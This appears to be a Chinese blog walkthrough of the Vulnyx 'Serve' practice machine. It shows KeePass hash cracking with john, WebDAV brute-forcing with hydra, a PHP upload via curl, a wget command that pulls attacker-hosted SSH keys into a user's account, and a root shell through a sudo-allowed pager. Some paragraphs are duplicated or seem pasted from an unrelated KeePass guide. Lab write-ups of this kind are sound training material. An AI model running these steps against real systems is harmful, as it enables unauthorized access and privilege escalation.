---
date: 2024-10-22T22:20:19+08:00
title : 'Vulnyx-Serve'
categories:
  - Target Machine
tags:
  - vulnyx
---

WebDAV 基于 HTTP 协议的通信协议，在GET、POST、HEAD等几个HTTP标准方法以外添加了一些新的方法，使应用程序可对Web Server直接读写，并支持写文件锁定(Locking)及解锁(Unlock)，还可以支持文件的版本控制。

WebDAV 基于 HTTP 协议的通信协议，在GET、POST、HEAD等几个HTTP标准方法以外添加了一些新的方法，使应用程序可对Web Server直接读写，并支持写文件锁定(Locking)及解锁(Unlock)，还可以支持文件的版本控制。因为基于HTTP，在广域网上共享文件有天然的优势，移动端文件管理APP也大多支持WebDAV协议。使用HTTPS还能保安全性。Apache和Nginx支持WebDAV，可作为WebDAV文件共享服务器软件。也可以使用专门的WebDAV软件部署。

.sql .sqlite .db .kdbx  一些常见的数据库文件

burpsuite  抓下包

```text
GET /webdav HTTP/1.1
Host: 192.168.31.208
Cache-Control: max-age=0
Authorization: Digest username="admin", realm="webdav", nonce="3wSUDBIlBgA=07713c80dcf2d5fb906714616913d78c78a2b8da", uri="/webdav", algorithm=MD5, response="318f1de23aef3f053d898f3866d50c73", qop=auth, nc=00000002, cnonce="2d9e45c729ae1d92"
Accept-Language: zh-CN,zh;q=0.9
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.6668.71 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate, br
Connection: keep-alive

Digest, Base64
```

数据库同步和加密方式

如果你在使用Windows10，建议将keepass数据库直接存储在OneDrive文件夹中。因为OneDrive已经集成到了Windows文件资源管理器中，而且OneDrive网页版可查看文件版本历史记录和回收站，即使操作失误或误删文件也有补救的余地。

在创建数据库时keepass提供了3种可任意组合的加密方式：【管理密码】【密钥文件/提供器】和【Windows 用户账户】，也就是说一共可以组合出8种不同的加密方式。追求更高安全性可以了解一下OtpKeyProv：每次打开数据库需要输入至少3个一次性的6位数安全码，但是必须要有一个YubiKey硬件或一台装有Google身份验证器的备用手机，而且这种加密方式的容错率和安全性有所冲突，本文篇幅所限不再赘述。所以综合安全性，易用性，跨平台等多方面因素，建议使用【管理密码】+【密钥文件/提供器】的加密方式。其中【密钥文件/提供器】可使用任意类型文件（图片，文档，音频，视频等），它的工作原理是使用SHA-256对密钥文件进行哈希处理并将生成的32个字节用作密钥，因此请妥善保存密钥文件，不要随意修改（重命名无影响）。你可以使用一张家人的照片，一首喜欢的歌或一段不可描述的视频作为密钥文件，谁又能猜得到呢？（使用100mb以上的文件作为密钥文件会明显影响解锁速度）

```text
$ keepass2john db.kdbx > db.hash
$ john db.hash --wordlist=/usr/share/wordlists/rockyou.txt

$ john --show db.hash
db:dreams
1 password hash cracked, 0 left



$ crunch 9 9 -t w3bd4v%%% -o password.dir

$ hydra -L user.txt -P password.dir http-get://192.168.231.111/webdav -V
[80][http-get] host: 192.168.231.111   login: admin   password: w3bd4v513

$ curl --digest --help
Usage: curl [options...] <url>
 -d, --data <data>      HTTP POST data
 -f, --fail            Fail fast with no output on HTTP errors
 -h, --help <subject>   Get help for commands
 -o, --output <file>    Write to file instead of stdout
 -O, --remote-name   Write output to file named as remote file
 -i, --show-headers     Show response headers in output
 -s, --silent           Silent mode
 -T, --upload-file <file>  Transfer local FILE to destination
 -u, --user <user:password>  Server user and password
 -A, --user-agent <name>  Send User-Agent <name> to server
 -v, --verbose          Make the operation more talkative
 -V, --version          Show version number and quit

This is not the full help; this menu is split into categories.
Use "--help category" to get an overview of all categories, which are:
auth, connection, curl, deprecated, dns, file, ftp, global,
http, imap, ldap, output, pop3, post, proxy, scp, sftp,
smtp, ssh, telnet, tftp, timeout, tls, upload, verbose.
Use "--help all" to list all options
Use "--help [option]" to view documentation for a given option

$ curl --digest  -u admin:w3bd4v513 -T 1.php http://192.168.231.111/webdav/
<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>201 Created</title>
</head><body>
<h1>Created</h1>
<p>Resource /webdav/1.php has been created.</p>
<hr />
<address>Apache/2.4.38 (Debian) Server at 192.168.231.111 Port 80</address>
</body></html>

/usr/bin/script -qc /bin/bash /dev/null

www-data@MiWiFi-RD04-srv:/var/www$ sudo -u teo wget http://192.168.31.10:12345/authorized_keys -O /home/teo/.ssh/authorized_keys
sudo: unable to resolve host MiWiFi-RD04-srv: Name or service not known
--2024-10-24 16:33:18--  http://192.168.31.10:12345/authorized_keys
Connecting to 192.168.31.10:12345... connected.
HTTP request sent, awaiting response... 200 OK
Length: 566
Saving to: '/home/teo/.ssh/authorized_keys'

/home/teo/.ssh/auth 100%[===================>]     566  --.-KB/s    in 0s

2024-10-24 16:33:18 (148 MB/s) - '/home/teo/.ssh/authorized_keys' saved [566/566]

www-data@MiWiFi-RD04-srv:/var/www$ sudo -u teo wget http://192.168.31.10:12345/authorized_keys -O /home/teo/.ssh/authorized_keys
sudo: unable to resolve host MiWiFi-RD04-srv: Name or service not known
--2024-10-24 16:33:18--  http://192.168.31.10:12345/authorized_keys
Connecting to 192.168.31.10:12345... connected.
HTTP request sent, awaiting response... 200 OK
Length: 566
Saving to: '/home/teo/.ssh/authorized_keys'

/home/teo/.ssh/auth 100%[===================>]     566  --.-KB/s    in 0s

2024-10-24 16:33:18 (148 MB/s) - '/home/teo/.ssh/authorized_keys' saved [566/566]

teo@MiWiFi-RD04-srv:~$ sudo -l
sudo: unable to resolve host MiWiFi-RD04-srv: Nombre o servicio desconocido
Matching Defaults entries for teo on MiWiFi-RD04-srv:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin
User teo may run the following commands on MiWiFi-RD04-srv:
    (root) NOPASSWD: /usr/local/bin/bro


teo@MiWiFi-RD04-srv:~$ sudo /usr/local/bin/bro help
sudo: unable to resolve host MiWiFi-RD04-srv: Nombre o servicio desconocido
/var/lib/gems/2.5.0/gems/commander-4.1.5/lib/commander/user_interaction.rb:328: warning: constant ::NIL is deprecated
/var/lib/gems/2.5.0/gems/commander-4.1.5/lib/commander/user_interaction.rb:328: warning: constant ::Data is deprecated
/var/lib/gems/2.5.0/gems/commander-4.1.5/lib/commander/user_interaction.rb:328: warning: constant ::TRUE is deprecated
/var/lib/gems/2.5.0/gems/commander-4.1.5/lib/commander/user_interaction.rb:328: warning: constant ::FALSE is deprecated
/var/lib/gems/2.5.0/gems/commander-4.1.5/lib/commander/user_interaction.rb:328: warning: constant ::Fixnum is deprecated
/var/lib/gems/2.5.0/gems/commander-4.1.5/lib/commander/user_interaction.rb:328: warning: constant ::Bignum is deprecated
  NAME:

    bro

  DESCRIPTION:

    Highly readable supplement to man pages.

    Shows simple, concise examples for commands.

  COMMANDS:

    ...no                Downvote an entry, bro
    add                  Add an entry, bro
    help                 Display global or [command] help documentation.
    lookup               Lookup an entry, bro. Or just call bro [COMMAND]
    no                   Downvote an entry, bro
    thanks               Upvote an entry, bro

  GLOBAL OPTIONS:

    -h, --help
        Display help documentation

    -v, --version
        Display version information

    -t, --trace
        Display backtrace when an error occurs


teo@MiWiFi-RD04-srv:~$ sudo /usr/local/bin/bro wget
!sh
```

提权成功

```text
root@MiWiFi-RD04-srv:/home/teo# id
uid=0(root) gid=0(root) grupos=0(root)

root@MiWiFi-RD04-srv:~# cat root.txt
981f4425d4ffcb3fb2fe145463b1d476
```
